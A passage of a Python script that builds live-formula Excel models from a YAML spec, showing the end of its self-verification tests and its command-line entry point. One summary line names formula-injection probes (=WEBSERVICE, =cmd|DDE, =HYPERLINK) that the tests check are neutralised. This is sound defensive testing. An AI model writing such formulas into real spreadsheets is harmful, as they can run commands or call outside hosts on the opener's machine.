                        [soffice, "--headless", "--convert-to", "xlsx:Calc MS Excel 2007 XML",
                         "--outdir", str(conv), str(d_path)],
                        capture_output=True, timeout=120,
                        env={**os.environ, "HOME": str(tmp)})
                    dre = conv / d_path.name
                    if proc.returncode != 0 or not dre.exists():
                        engine_note += "; debt block skipped (LibreOffice could not convert it)"
                    else:
                        dwb2 = openpyxl.load_workbook(dre, data_only=True)
                        gmin = dwb2["Calculation"].cell(row=mrow, column=c0).value
                        gbal = dwb2["Calculation"].cell(row=brow, column=cN).value
                        if gmin is None or not near(float(gmin), want_min, 1e-6):
                            failures.append(
                                f"LibreOffice recalculated the debt block's minimum DSCR as "
                                f"{gmin}, expected {want_min}")
                        if gbal is None or not near(float(gbal), want_bal, 1e-6):
                            failures.append(
                                f"LibreOffice recalculated the debt block's final loan balance "
                                f"as {gbal}, expected {want_bal}")
                        engine_note += " on the fixture and on the debt block"
                if round_engine is not None:
                    r_path, rrow, rcol = round_engine
                    proc = subprocess.run(
                        [soffice, "--headless", "--convert-to", "xlsx:Calc MS Excel 2007 XML",
                         "--outdir", str(conv), str(r_path)],
                        capture_output=True, timeout=120,
                        env={**os.environ, "HOME": str(tmp)})
                    rre = conv / r_path.name
                    if proc.returncode != 0 or not rre.exists():
                        engine_note += "; rounding skipped (LibreOffice could not convert it)"
                    else:
                        rwb2 = openpyxl.load_workbook(rre, data_only=True)
                        grd = rwb2["Calculation"].cell(row=rrow, column=rcol).value
                        if grd is None or not near(float(grd), 51.0, 1e-9):
                            failures.append(
                                f"LibreOffice recalculated the rounded headline as {grd}, "
                                "expected 51; the console certified a different number")
                        engine_note += " and on ROUND"
        except subprocess.TimeoutExpired:
            engine_note = "skipped (LibreOffice timed out)"
        except OSError as exc:
            engine_note = f"skipped (LibreOffice could not be run: {exc})"

    # 10. the spec errors that must fail loudly, do fail loudly
    bad_specs = {
        "undefined name": ("calculations", lambda s: s["calculations"][1].update(
            {"formula": "attendees*price_that_does_not_exist"})),
        "circular reference": ("calculations", lambda s: s["calculations"][1].update(
            {"formula": "profit*fee_per_attendee"})),
        "sensitivity axis that does not exist": ("sensitivity", lambda s: s["sensitivity"]["rows"].update(
            {"assumption": "no_such_assumption"})),
        "non-numeric assumption": ("assumptions", lambda s: s["assumptions"][0].update(
            {"value": "about forty"})),
        "undeclared literal": ("calculations", lambda s: s["calculations"][1].update(
            {"formula": "attendees*fee_per_attendee*0.93"})),
        "prev without a first period": ("calculations", lambda s: s["calculations"][0].pop("first_formula")),
        "percentage axis over a zero assumption": ("sensitivity", lambda s: (
            s["assumptions"][3].update({"value": 0}),
            s["sensitivity"]["cols"].update({"assumption": "cost_per_attendee",
                                             "pct": [-25, 0, 25]}))),
        "a repeated sensitivity axis point": ("sensitivity", lambda s: s["sensitivity"]["rows"].update(
            {"values": [0.0, 0.05, 0.05, 0.15]})),
        "a model wider than 60 columns": ("model", lambda s: s["model"].update(
            {"periods": [f"P{i}" for i in range(200)]})),
        "min() over a whole row inside a calculation row": ("calculations", lambda s: s[
            "calculations"][4].update({"formula": "min(revenue)"})),
        "min() over an assumption rather than a row": ("outputs", lambda s: s["outputs"][0].update(
            {"formula": "min(fee_per_attendee)"})),
        "a cross-check with only one side": ("cross_checks", lambda s: s["cross_checks"][0].pop(
            "stated")),
        # The interview picks the axes from confidence and the headline from what the user
        # asked for, and those two answers do not always meet. An axis the gridded output
        # never reads prints the same number down every row of the grid: a table that looks
        # like an analysis and varies nothing, exactly as a pct: axis over a zero does.
        "an axis the gridded output does not depend on": ("sensitivity", lambda s: (
            s["outputs"].append({"name": "fee_coverage", "label": "Fee over variable cost",
                                 "unit": "multiple", "format": "multiple",
                                 "formula": "fee_per_attendee/cost_per_attendee"}),
            s["sensitivity"].update({"output": "fee_coverage"}))),
    }
    for label, (_key, mutate) in bad_specs.items():
        spec = json.loads(json.dumps(FIXTURE))
        mutate(spec)
        try:
            build_spec(spec, "bad fixture")
        except SpecError:
            continue
        except Exception as exc:  # noqa: BLE001
            failures.append(f"{label}: raised {type(exc).__name__} instead of a clear SpecError: {exc}")
            continue
        failures.append(f"{label}: the spec was accepted when it should have been rejected")

    # 11. a model that divides by zero is refused, and leaves no file behind
    zspec = json.loads(json.dumps(FIXTURE))
    zspec["assumptions"][1]["value"] = 0
    zspec["outputs"].append({"name": "unit_margin", "label": "Margin per fee", "unit": "multiple",
                             "format": "multiple", "formula": "sum(profit)/first(revenue)"})
    zpath = tmp / "divzero.xlsx"
    try:
        zm = build_spec(zspec, "div-by-zero fixture")
        zlay = build_workbook(zm, zpath)
        evaluate_artifact(zm, zlay, zpath)
        failures.append("a model that divides by zero was accepted; Excel would show #DIV/0!")
    except SpecError as exc:
        if "zero" not in str(exc).lower():
            failures.append(f"the divide-by-zero message does not say what is wrong: {exc}")

    # 12. malformed FILES are refused by load_spec with exit code 2, not a traceback
    file_cases = {
        "a directory instead of a file": (tmp, None),
        "a non-UTF-8 binary file": (tmp / "binary.yaml", b"\xf1\x00\xff\xfe rubbish"),
        "a UTF-16 spec": (tmp / "utf16.yaml", "model:\n  title: x\n".encode("utf-16")),
        "duplicate keys in one block": (
            tmp / "dupe.yaml",
            b"model:\n  title: A\nassumptions:\n  - name: a\n    value: 1\n    value: 2\n"),
    }
    for label, (p, blob) in file_cases.items():
        if blob is not None:
            Path(p).write_bytes(blob)
        proc = subprocess.run(
            [sys.executable, str(Path(__file__).resolve()), "--spec", str(p),
             "--out", str(tmp / "never.xlsx")],
            capture_output=True, text=True, timeout=120)
        if proc.returncode == 0:
            failures.append(f"{label}: accepted when it should have been rejected")
        elif "Traceback" in proc.stderr:
            failures.append(f"{label}: dumped a traceback instead of one clear line:\n{proc.stderr[-300:]}")
        elif not proc.stderr.strip().startswith("build_model:"):
            failures.append(f"{label}: stderr is not a one-line build_model message: {proc.stderr[:200]!r}")
        if (tmp / "never.xlsx").exists():
            failures.append(f"{label}: a workbook was left on disk after the failure")
            (tmp / "never.xlsx").unlink()

    # 13. both sensitivity axes are the least confident assumptions, and the build says so
    #
    # The rule is stated flatly in SKILL.md and the check used to accept any pair that
    # touched the weakest two at all, so one low-confidence axis gridded against a
    # confident one passed in silence. That is the common way to get it wrong, and it
    # understates the spread the grid exists to show. The tie case is here because the
    # fix must compare confidence, not two particular names: the skill's own debt block
    # has three assumptions marked low, and picking any two of them is correct.
    # The last case is the other edge: one assumption is weaker than every other and two
    # tied above it are gridded instead, which a set built from the second weakest level
    # down would wave through even though the weakest number never moves.
    axis_cases = {
        "one least-confident axis and one confident one": (True, lambda s: s["sensitivity"][
            "cols"].update({"assumption": "fee_per_attendee"})),
        "two confident axes": (True, lambda s: (
            s["sensitivity"]["rows"].update({"assumption": "attendees_year1",
                                             "values": [30, 40, 50]}),
            s["sensitivity"]["cols"].update({"assumption": "fee_per_attendee"}))),
        "both least-confident axes": (False, lambda s: None),
        "a third assumption tied at the same low confidence": (False, lambda s: (
            s["assumptions"][4].update({"confidence": "low"}),
            s["sensitivity"]["cols"].update({"assumption": "fixed_cost_per_year"}))),
        "a uniquely weakest assumption skipped for two tied above it": (True, lambda s: (
            [a.update({"confidence": "medium"}) for a in s["assumptions"]
             if a["name"] in ("cost_per_attendee", "attendees_year1")],
            s["sensitivity"]["rows"].update({"assumption": "cost_per_attendee",
                                             "values": [300, 400, 500]}),
            s["sensitivity"]["cols"].update({"assumption": "fixed_cost_per_year"}))),
        # The weakest number in the spec is sometimes one the model is deliberately not
        # driven by: a figure carried only as the `stated:` side of a cross-check. It can
        # never be an axis -- the gridded output does not read it, which is refused above --
        # so naming it here would send the user to a pair nobody can build.
        "an unrated assumption that only feeds a cross-check": (False, lambda s: [
            a.pop("confidence") for a in s["assumptions"]
            if a["name"] == "budgeted_revenue_year1"]),
    }
    for label, (want_warning, mutate) in axis_cases.items():
        spec = json.loads(json.dumps(FIXTURE))
        mutate(spec)
        try:
            am = build_spec(spec, "sensitivity axis fixture")
        except SpecError as exc:
            failures.append(f"{label}: the spec did not build: {exc}")
            continue
        warned = any("least confident" in w for w in am.warnings)
        if warned != want_warning:
            failures.append(
                f"{label}: the build " + ("said nothing" if want_warning else "warned")
                + " about the sensitivity axes not being the least confident assumptions")

    # 14. the build performs Notes-sheet check 2 itself, and says what it ignored
    #
    # Check 2 -- change an assumption, watch the outputs move -- is the one check on that
    # sheet an assistant with no spreadsheet application cannot run, and it is the check
    # that catches a model wired to the wrong assumption. The build now runs it on the
    # saved file. The second half here is the direction that matters more: a model whose
    # headline is clamped is a legitimate model, so a grid that does not move is a warning
    # and never a refusal.
    live_out = tmp / "live.xlsx"
    try:
        lm = build_spec(json.loads(json.dumps(FIXTURE)), "live-check fixture")
        llay = build_workbook(lm, live_out)
        lres = evaluate_artifact(lm, llay, live_out)
        lres["live"] = live_check(lm, llay, live_out, lres)
        live = lres["live"]
        if live is None or live.get("error"):
            failures.append(f"the build did not perform check 2 on the saved file: {live}")
        else:
            if live["name"] in ("attendee_growth", "cost_per_attendee"):
                failures.append(
                    "check 2 nudged a sensitivity axis when an off-axis assumption was "
                    "available; that only re-centres the axis instead of moving the grid")
            if not live["moved"] or not live["grid_moved"]:
                failures.append(
                    "changing an assumption on a live fixture did not move the headline and the "
                    f"grid: {live}")
            if any("does not move" in w for w in lm.warnings):
                failures.append("a model that does react was warned about anyway")
            before = openpyxl.load_workbook(live_out)["Assumptions"].cell(
                row=lm.by_name(live["name"]).row, column=2).value
            if not near(float(before), live["from"], 1e-9):
                failures.append(
                    "check 2 wrote its nudge into the workbook that was handed over; it must "
                    "only ever change a scratch copy in memory")

        cspec = json.loads(json.dumps(FIXTURE))
        cspec["assumptions"].append(
            {"name": "guaranteed_fee", "label": "Guaranteed minimum from the sponsor",
             "value": 400000, "unit": "USD", "format": "money", "confidence": "high",
             "changes": "annually", "source": "Sponsorship agreement, clause 4"})
        cspec["outputs"][0]["formula"] = "max(guaranteed_fee, sum(profit))"
        clamped = tmp / "clamped.xlsx"
        cm = build_spec(cspec, "clamped fixture")
        clay = build_workbook(cm, clamped)
        cres = evaluate_artifact(cm, clay, clamped)
        cres["live"] = live_check(cm, clay, clamped, cres)
        if not any("does not move" in w for w in cm.warnings):
            failures.append(
                "a headline clamped by a floor did not move when its assumption changed and "
                "nothing said so")
        if not any("same number" in w for w in cm.warnings):
            failures.append("a sensitivity grid with identical cells throughout was not flagged")
        if not clamped.exists():
            failures.append(
                "a model whose headline is clamped was refused; a floor is a legitimate model "
                "and this must be a warning, not a refusal")
    except SpecError as exc:
        failures.append(f"the check-2 fixtures no longer build: {exc}")
    except AssertionError as exc:
        failures.append(str(exc))

    # 15. keys this builder does not read are named, not swallowed
    #
    # `tolerence: 0.10` leaves a cross-check on the 2 percent default, `first_fromula:`
    # leaves an off-by-one in place, and both used to pass without a word.
    typo_spec = json.loads(json.dumps(FIXTURE))
    typo_spec["assumptions"][0]["confidance"] = "high"
    typo_spec["cross_checks"][0]["tolerence"] = 0.10
    typo_spec["calculations"][1]["owner"] = "Finance"
    try:
        tm = build_spec(typo_spec, "unknown-key fixture")
        text = " ".join(tm.warnings)
        for want in ("'confidance'", "'confidence'", "'tolerence'", "'tolerance'", "'owner'"):
            if want not in text:
                failures.append(f"an ignored key was not reported to the user: {want} missing")
        if "notes:" not in text:
            failures.append(
                "the message for a key with no near match does not say what to do with it")
    except SpecError as exc:
        failures.append(f"a spec with an ignored key was refused instead of warned: {exc}")
    clean = build_spec(json.loads(json.dumps(FIXTURE)), "clean fixture")
    if any("does not use" in w for w in clean.warnings):
        failures.append("a spec using only documented keys was warned about anyway: "
                        + "; ".join(w for w in clean.warnings if "does not use" in w))

    # 16. --check builds, evaluates, reports, and writes nothing
    check_spec = tmp / "check-spec.yaml"
    check_spec.write_text(yaml.safe_dump(FIXTURE), encoding="utf-8")
    proc = subprocess.run(
        [sys.executable, str(Path(__file__).resolve()), "--spec", str(check_spec), "--check"],
        capture_output=True, text=True, timeout=180, cwd=str(tmp))
    if proc.returncode != 0:
        failures.append(f"--check failed on a valid spec: {proc.stderr[-300:]}")
    if "No file was written" not in proc.stdout:
        failures.append("--check does not say that no file was written")
    if "base case" not in proc.stdout or "characters of the 8,000" not in proc.stdout:
        failures.append(
            "--check does not report the base case and the size of a grid cell, which is what "
            "makes it worth running before a long model is committed to")
    strays = [p.name for p in tmp.glob("*.xlsx") if p.name.startswith("check-spec")]
    if strays:
        failures.append(f"--check left a workbook behind: {strays}")

    # 16b. --example-spec never writes over a file that is already there
    #
    # The starter and the spec the interview was written into share a name in every
    # example on this skill's pages (./model-spec.yaml). A second --example-spec aimed at
    # that path used to replace an hour of the user's answers with the template and print
    # "Starter spec written", and nothing in the workflow could get them back.
    keep = tmp / "model-spec.yaml"
    keep.write_text("# the user's own spec, already edited\n", encoding="utf-8")
    before_bytes = keep.read_bytes()
    proc = subprocess.run(
        [sys.executable, str(Path(__file__).resolve()), "--example-spec", str(keep)],
        capture_output=True, text=True, timeout=120, cwd=str(tmp))
    if proc.returncode == 0:
        failures.append("--example-spec wrote over a spec that already existed")
    if keep.read_bytes() != before_bytes:
        failures.append("--example-spec overwrote an existing file; the user's spec is gone")
    if "already exists" not in proc.stderr:
        failures.append("--example-spec refused an existing path without saying why")
    fresh = tmp / "starter-spec.yaml"
    proc = subprocess.run(
        [sys.executable, str(Path(__file__).resolve()), "--example-spec", str(fresh)],
        capture_output=True, text=True, timeout=120, cwd=str(tmp))
    if proc.returncode != 0 or not fresh.exists():
        failures.append(f"--example-spec no longer writes to a free path: {proc.stderr[-200:]}")

    # 16c. an assumption an output is mathematically indifferent to is not a defect
    #
    # A ratio divides two figures that both scale with the same driver, so the driver
    # cancels: fees/cost does not move when headcount does, and that is the arithmetic
    # being right. Check 2 used to nudge the first assumption it found, watch nothing
    # happen and warn that a row was missing -- on a correct model, in a warning SKILL.md
    # step 4 tells the assistant to quote to the user.
    ratio_spec = json.loads(json.dumps(FIXTURE))
    ratio_spec["outputs"].append(
        {"name": "cost_per_attendee_all_in", "label": "Cost per attendee, all in",
         "unit": "USD", "format": "money",
         "formula": "(sum(variable_cost)+sum(fixed_cost))/sum(attendees)"})
    ratio_spec["outputs"].append(
        {"name": "recovery", "label": "Revenue as a multiple of variable cost",
         "unit": "multiple", "format": "multiple",
         "formula": "sum(revenue)/sum(variable_cost)"})
    ratio_spec["sensitivity"] = {
        "output": "recovery",
        "rows": {"assumption": "attendee_growth", "values": [0.0, 0.05, 0.10, 0.15, 0.20]},
        "cols": {"assumption": "cost_per_attendee", "pct": [-25, -12.5, 0, 12.5, 25]},
    }
    try:
        rm = build_spec(ratio_spec, "scale-invariant ratio fixture")
        r_out = tmp / "ratio.xlsx"
        rlay = build_workbook(rm, r_out)
        rres = evaluate_artifact(rm, rlay, r_out)
        rres["live"] = live_check(rm, rlay, r_out, rres)
        rlive = rres["live"]
        if any("does not move" in w for w in rm.warnings):
            failures.append(
                "a ratio that is mathematically indifferent to one of its inputs was reported "
                "as a model that does not react: "
                + "; ".join(w for w in rm.warnings if "does not move" in w)[:200])
        if rlive is None or rlive.get("error"):
            failures.append(f"check 2 did not run on the ratio fixture: {rlive}")
        elif not rlive["moved"]:
            failures.append(
                "check 2 handed over 'did not move' as its evidence when another assumption "
                "would have moved the headline")
        elif rlive["name"] == "attendees_year1":
            failures.append(
                "check 2 stayed on the assumption the ratio cancels out instead of moving to "
                "one the headline answers to")
    except SpecError as exc:
        failures.append(f"a legitimate ratio output was refused: {exc}")

    # 16d. the grid-ceiling refusal names an output that would fit
    #
    # "Choose a simpler output" cannot be acted on by someone who cannot see which of their
    # outputs is shallower. min(row) and sum(row) inline every period, so the shape SKILL.md
    # recommends for a covenant headline is the shape most likely to hit this ceiling.
    over_spec = json.loads(json.dumps(FIXTURE))
    over_spec["model"]["periods"] = ["M%d" % (i + 1) for i in range(12)]
    over_spec["calculations"].append(
        {"name": "cumulative_profit", "label": "Cumulative profit", "unit": "USD",
         "format": "money", "first_formula": "profit", "formula": "prev(cumulative_profit)+profit"})
    over_spec["outputs"].append(
        {"name": "deepest_hole", "label": "Deepest cumulative deficit", "unit": "USD",
         "format": "money", "formula": "min(cumulative_profit)"})
    over_spec["sensitivity"]["output"] = "deepest_hole"
    try:
        build_workbook(build_spec(over_spec, "grid ceiling fixture"), tmp / "over.xlsx")
        failures.append("a grid formula past 8,000 characters was written anyway")
    except SpecError as exc:
        text = str(exc)
        if "total_profit" not in text:
            failures.append(
                "the grid-ceiling refusal does not name an output that would fit on the same "
                f"two axes, so 'choose a simpler output' cannot be acted on: {text[:200]}")

    # 17. the break-even counting pattern printed in references/spec-format.md works
    #
    # "When does this pay for itself" is the commonest question a small plan asks, and
    # without if() the answer is a flag row counted across the periods. The block on that
    # page is built here so a user who copies it cannot be the one who finds out it drifted.
    try:
        bspec2 = doc_block_spec(BREAKEVEN_MARK)
        bm = build_spec(json.loads(json.dumps(bspec2)), "break-even block (spec-format.md)")
        b_out = tmp / "breakeven.xlsx"
        blay = build_workbook(bm, b_out)
        bres = evaluate_artifact(bm, blay, b_out)
        got = bres["outputs"].get("months_of_top_up")
        if got is None:
            failures.append(
                "the break-even block in references/spec-format.md no longer defines "
                "months_of_top_up")
        elif not near(got, BREAKEVEN_ANSWER, 1e-9):
            failures.append(
                f"the break-even block counts {got} periods of top-up; references/spec-format.md "
                f"documents {BREAKEVEN_ANSWER}. One of the two has drifted.")
    except SpecError as exc:
        failures.append(f"the break-even block in {DEBT_DOC.name} no longer builds: {exc}")
    except AssertionError as exc:
        failures.append(str(exc))

    shutil.rmtree(tmp, ignore_errors=True)

    if failures:
        sys.stderr.write("build_model --verify FAILED\n")
        for f in failures:
            sys.stderr.write(f"  - {f}\n")
        return 1

    print("build_model --verify passed")
    print("  fixture model built, reopened, and every calculation cell confirmed to be a formula")
    print(f"  {len(FIXTURE['assumptions'])} defined names resolve to numeric input cells on the "
          "Assumptions sheet")
    print("  20 calculation cells and 3 outputs evaluate to the hand-computed answers")
    print("  25 sensitivity cells evaluate correctly, vary in both directions, and the boxed")
    print("    centre cell is visually distinct and equals the base case")
    print("  1 unsourced assumption flagged on the cell, in the status column and on Notes")
    print("  7 formula-injection probes (=WEBSERVICE, =cmd|DDE, =HYPERLINK, + @ - tab) written")
    print("    back as inert text, with no external reference anywhere in the package")
    print("  assets/example-spec.yaml still produces the three headline figures this")
    print("    script pins (the markdown is not read; check it by eye if you edited it)")
    print(f"  the debt block in references/spec-format.md builds and matches a closed form on")
    print(f"    {debt_checks} figures: the interest-only-to-amortising switch, the loan balance")
    print("    with and without an interest-only period, the minimum DSCR as an output, and an")
    print("    equity multiple over contributed capital rather than netted cash flow")
    print("  a cross-check that does not reconcile stops the build; one that agrees is written")
    print("    onto the Calculation sheet as two live formulas and their difference")
    print("  round() is Excel's ROUND on 18 figures and on a built workbook whose headline")
    print("    and grid land on exact halves: halves go away from zero, not to even")
    print(f"  {len(axis_cases)} sensitivity-axis pairings: both axes must be the least confident")
    print("    assumptions, with ties allowed, and the build says so when they are not")
    print("  check 2 from the Notes sheet performed on the saved file: an assumption changed in")
    print("    a scratch copy moves the headline and the grid, a clamped model warns instead of")
    print("    refusing, and the file handed over is never the one that was edited")
    print("  keys the builder does not read are named with the key they were probably meant to")
    print("    be, and a spec using only documented keys draws no such warning")
    print("  --check builds, evaluates, prints the base case and the size of a grid cell, and")
    print("    leaves no file on disk")
    print("  --example-spec refuses a path that already holds a file, so the starter template")
    print("    can never replace the spec the interview was written into")
    print("  an output a driver cancels out of (a ratio, a margin, a multiple) is not reported")
    print("    as a model that does not react; check 2 moves to an assumption it does answer to")
    print("  a grid formula past the character ceiling is refused naming an output of the same")
    print("    model that fits on the same two axes, with what it costs")
    print("  the break-even block in references/spec-format.md counts "
          f"{BREAKEVEN_ANSWER:.0f} periods of top-up,")
    print("    which is the figure that page documents")
    print(f"  {len(bad_specs)} malformed specs and a divide-by-zero model rejected with a stated reason")
    print(f"  {len(file_cases)} malformed spec FILES rejected with one line on stderr, no traceback, no file left")
    print(f"  independent engine check: {engine_note}")
    return 0


# --------------------------------------------------------------------------
# main
# --------------------------------------------------------------------------

def main(argv=None) -> int:
    ap = argparse.ArgumentParser(
        description="Build a live-formula Excel model from an assumption spec.")
    ap.add_argument("--spec", help="path to the model spec (.yaml or .json)")
    ap.add_argument("--out", default=None,
                    help="output .xlsx path (default: <spec name>-model.xlsx in the current directory)")
    ap.add_argument("--check", action="store_true",
                    help="build and evaluate the spec in a scratch directory, print everything a "
                         "real build prints, and write no file")
    ap.add_argument("--example-spec", metavar="PATH",
                    help="write a starter spec to PATH and exit")
    ap.add_argument("--verify", action="store_true",
                    help="build a fixture model, reopen it and assert it is genuinely live")
    args = ap.parse_args(argv)

    if args.verify:
        return run_verify()

    if args.example_spec:
        if not EXAMPLE_SPEC.exists():
            die(f"bundled example spec is missing at {EXAMPLE_SPEC}")
        dest = Path(args.example_spec).expanduser().resolve()
        # The starter is a template, never a replacement. `./model-spec.yaml` is the name
        # SKILL.md, this file's own header comment and the worked example all use, so the
        # path a second `--example-spec` is aimed at is usually the spec the interview has
        # already been written into -- and that file is an hour of the user's answers that
        # no rebuild recovers. Refuse rather than overwrite.
        if dest.exists():
            die(f"{dest} already exists, and the starter spec would overwrite it. If that is "
                "the spec you have been editing, its contents are the interview and nothing "
                "here can rebuild them. Write the starter somewhere else "
                f"(--example-spec {dest.with_name('starter-spec.yaml')}), or move the existing "
                "file out of the way first if you really do want to start again.")
        try:
            dest.parent.mkdir(parents=True, exist_ok=True)
            shutil.copyfile(EXAMPLE_SPEC, dest)
        except OSError as exc:
            die(f"could not write {dest}: {exc}")
        print(f"Starter spec written: {dest}")
        return 0

    if not args.spec:
        die("nothing to do: pass --spec SPEC.yaml, or --example-spec PATH, or --verify")

    spec_path = Path(args.spec).expanduser().resolve()
    data = load_spec(spec_path)
    try:
        model = build_spec(data, spec_path.name)
    except SpecError as exc:
        die(str(exc))

    if args.check:
        # Same build, same evaluation, same warnings; the workbook is thrown away. This is
        # the loop for getting a spec right, so that an unfamiliar formula language is not
        # written blind against a file the user is waiting for.
        staging = Path(tempfile.mkdtemp(prefix=".build_model_check_"))
        tmp_out = staging / (spec_path.stem + "-model.xlsx")
        try:
            try:
                lay = build_workbook(model, tmp_out)
                result = evaluate_artifact(model, lay, tmp_out)
                result["live"] = live_check(model, lay, tmp_out, result)
            except SpecError as exc:
                die(str(exc))
            except AssertionError as exc:
                die(f"the saved workbook does not evaluate: {exc}")
            except RecursionError:
                die("the model is too deeply nested to evaluate; simplify the formula chain.")
            summarise(model, lay, tmp_out, result, written=False)
        finally:
            shutil.rmtree(staging, ignore_errors=True)
        return 0

    out_path = Path(args.out).expanduser().resolve() if args.out else \
        Path.cwd() / (spec_path.stem + "-model.xlsx")
    if out_path.is_dir():
        out_path = out_path / (spec_path.stem + "-model.xlsx")
    if out_path.suffix.lower() != ".xlsx":
        die(f"output must end in .xlsx, got {out_path.name}")

    # Build and evaluate in a temporary file. The real path is only ever created
    # once the saved workbook has been reopened and shown to evaluate cleanly, so
    # a failed model never leaves a broken .xlsx sitting on disk.
    try:
        out_path.parent.mkdir(parents=True, exist_ok=True)
        # staged beside the target so the final move is atomic on the same filesystem
        staging = Path(tempfile.mkdtemp(prefix=".build_model_", dir=str(out_path.parent)))
    except OSError as exc:
        die(f"could not write into {out_path.parent}: {exc.strerror or exc}")
    tmp_out = staging / out_path.name
    try:
        try:
            lay = build_workbook(model, tmp_out)
            result = evaluate_artifact(model, lay, tmp_out)
            result["live"] = live_check(model, lay, tmp_out, result)
        except SpecError as exc:
            die(str(exc))
        except AssertionError as exc:
            die(f"the saved workbook does not evaluate: {exc}")
        except RecursionError:
            die("the model is too deeply nested to evaluate; simplify the formula chain.")
        try:
            os.replace(tmp_out, out_path)
        except OSError as exc:
            die(f"could not write {out_path}: {exc.strerror or exc}")
    finally:
        shutil.rmtree(staging, ignore_errors=True)

    summarise(model, lay, out_path, result)
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except SpecError as exc:
        die(str(exc))
    except KeyboardInterrupt:
        die("interrupted", 130)
